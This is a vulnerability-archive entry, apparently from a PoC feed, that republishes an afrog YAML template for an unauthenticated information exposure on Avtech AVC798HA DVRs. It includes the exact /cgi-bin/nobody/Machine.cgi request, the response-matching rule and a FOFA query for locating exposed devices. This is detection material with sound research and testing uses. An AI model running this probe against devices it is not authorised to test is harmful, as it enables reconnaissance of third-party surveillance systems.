---
title: 'avtech-dvr-exposure: Avtech AVC798HA DVR Information Exposure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: Avtech AVC798HA DVR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/avtech-dvr-exposure.yaml
biupoc_url: https://poc.biu.life/ti/YnkawYRQvXHpzvi8wqEFDz0Aa2Tv1SiNPUtPuhAV3k5lieplwl5jG04HKMwWgJfTDUTN6L5j1JV2zLvarMaFPJITYbFg5yqZbNPptLI
references:
- https://github.com/geeknik/the-nuclei-templates/blob/main/avtech-dvr-exposure.yaml
- https://s4e.io/tools/avtech-avc798ha-dvr-detection-scanner
- https://github.com/NightRang3r/misc_nuclei_templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.3.7
- https://avtech.com.my/old/dvr_avc798ha.html
---

# avtech-dvr-exposure: Avtech AVC798HA DVR Information Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YnkawYRQvXHpzvi8wqEFDz0Aa2Tv1SiNPUtPuhAV3k5lieplwl5jG04HKMwWgJfTDUTN6L5j1JV2zLvarMaFPJITYbFg5yqZbNPptLI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Avtech AVC798HA DVR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Under the /cgi-bin/nobody folder every CGI script can be accessed without authentication.fofa: app="AVTECH-视频监控"

## PoC

```yaml
id: avtech-dvr-exposure

info:
  name: Avtech AVC798HA DVR Information Exposure
  author: geeknik
  severity: low
  verified: true
  description: |-
    Under the /cgi-bin/nobody folder every CGI script can be accessed without authentication.
    fofa: app="AVTECH-视频监控"
  reference:
    - http://www.avtech.com.tw/
  tags: avtech,dvr,exposure
  created: 2023/06/24

rules:
  r0:
    request:
      method: GET
      path: /cgi-bin/nobody/Machine.cgi?action=get_capability
    expression: response.status == 200 && response.body.bcontains(b"Firmware.Version=") && response.body.bcontains(b"MACAddress=") && response.body.bcontains(b"Product.Type=")
expression: r0()
```

独立文件：[`pocs/2025/2025_avtech-dvr-exposure-avtech-avc798ha-dvr-information-exposure.yaml`](../../pocs/2025/2025_avtech-dvr-exposure-avtech-avc798ha-dvr-information-exposure.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/avtech-dvr-exposure.yaml
- https://github.com/geeknik/the-nuclei-templates/blob/main/avtech-dvr-exposure.yaml
- https://s4e.io/tools/avtech-avc798ha-dvr-detection-scanner
- https://github.com/NightRang3r/misc_nuclei_templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.3.7
- https://avtech.com.my/old/dvr_avc798ha.html
